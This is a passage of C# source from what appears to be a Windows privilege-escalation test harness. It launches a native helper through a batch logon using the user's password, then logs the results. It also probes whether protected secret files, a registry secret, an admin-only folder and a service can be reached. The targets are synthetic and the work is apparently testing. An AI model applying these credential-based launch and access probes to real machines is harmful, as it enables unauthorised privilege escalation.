        Emit($"{phase}_DETAIL theftMethod={method} detail={detail.Replace("\r", " ").Replace("\n", " ")}");
        string sample = MarkerText(Path.Combine(_root, "out", $"{markerPrefix}-{_train}-0.txt"));
        Emit($"{phase}_SAMPLE {sample.Replace("\r", " ").Replace("\n", " | ")}");
    }

    private static void RunPrivLaunch(string selfSid, int rounds)
    {
        Emit($"RUNTIME={Environment.Version} RID={RuntimeInformation.RuntimeIdentifier}");
        Emit($"PRIVLAUNCH_BEGIN user={Environment.UserName} sid={selfSid} rounds={rounds} session={System.Diagnostics.Process.GetCurrentProcess().SessionId}");
        string detail = Native.ProbeBatchToken(Environment.UserName, _password);
        Emit($"PRIVLAUNCH_BATCHTOKEN {detail}");
        string fileTag = _train;
        if (!string.IsNullOrEmpty(_label) && _label != "none") fileTag = _train + "-" + _label;
        string helperExe = Path.Combine(_root, "bin", "EopBatchNative.exe");
        Emit($"PRIVLAUNCH_HELPER exists={File.Exists(helperExe)} path={helperExe}");
        if (!File.Exists(helperExe)) return;
        bool ok = Native.StartBatchLogonProcess(Environment.UserName, _password, helperExe, fileTag, 60000, out int pid, out string ndetail);
        Emit($"PRIVLAUNCH_HELPER_LAUNCH ok={ok} pid={pid} detail={ndetail}");
        if (pid > 0)
        {
            try
            {
                using var tk = System.Diagnostics.Process.Start(new System.Diagnostics.ProcessStartInfo("taskkill.exe",
                    "/F /T /PID " + pid) { CreateNoWindow = true, UseShellExecute = false, RedirectStandardOutput = true, RedirectStandardError = true });
                if (tk != null) tk.WaitForExit(5000);
            }
            catch { }
        }
        string nb = Path.Combine(_root, "out", $"native-batch-{fileTag}.txt");
        string ns = Path.Combine(_root, "out", $"native-sys-{fileTag}.txt");
        if (File.Exists(nb))
        {
            foreach (string line in File.ReadAllLines(nb)) Emit("NATIVE_BATCH " + line);
        }
        else
        {
            Emit("NATIVE_BATCH_MISSING " + nb);
        }
        if (File.Exists(ns))
        {
            foreach (string line in File.ReadAllLines(ns)) Emit("NATIVE_SYS " + line);
        }
        else
        {
            Emit("NATIVE_SYS_MISSING " + ns);
        }
    }

    private static string AdminPath() => Path.Combine(_root, "protected", "admin-secret.txt");
    private static string SystemPath() => Path.Combine(_root, "protected", "system-secret.txt");
    private static string HiddenPath() => Path.Combine(_root, "protected", "admin-only", "hidden-admin.txt");

    private static bool CanRead(string path, string token)
    {
        try { return File.ReadAllText(path).Contains(token, StringComparison.Ordinal); }
        catch { return false; }
    }

    private static bool CanReadReg()
    {
        try
        {
            using var k = Registry.LocalMachine.OpenSubKey(@"SOFTWARE\EOP416R3", false);
            return k?.GetValue("AdminSecret")?.ToString() == RegToken;
        }
        catch { return false; }
    }

    private static bool CanWriteAdminDir()
    {
        try
        {
            string p = Path.Combine(_root, "protected", "admin-only", "direct-write-" + _train + ".txt");
            File.WriteAllText(p, "SYNTH-EOP416R3-DIRECT-WRITE");
            return File.ReadAllText(p).Contains("DIRECT-WRITE", StringComparison.Ordinal);
        }
        catch { return false; }
    }

    private static bool CanStartTarget()
    {
        try
        {
            using var sc = new ServiceController("EopEsc416R3Target");
            sc.Start();
            if (sc.Status == ServiceControllerStatus.Running) sc.Stop();
            return true;
        }
        catch { return false; }
    }

    private static int MarkerCount(string path)
    {
        try { return File.Exists(path) ? File.ReadAllLines(path).Length : 0; }
        catch { return 0; }
    }

    private static string MarkerText(string path)
    {
        try { return File.Exists(path) ? File.ReadAllText(path) : string.Empty; }
        catch { return string.Empty; }
    }

    private static void Emit(string line)
    {
        Console.WriteLine(line);
        Buffer.AppendLine(line);
    }

    private static void Flush()
    {
        if (string.IsNullOrEmpty(_outPath)) return;
        try
        {
            File.WriteAllText(_outPath, Buffer.ToString());
        }
        catch
        {
            try { Console.Error.WriteLine("OUT_WRITE_FAILED " + _outPath); } catch { }
        }
    }
}
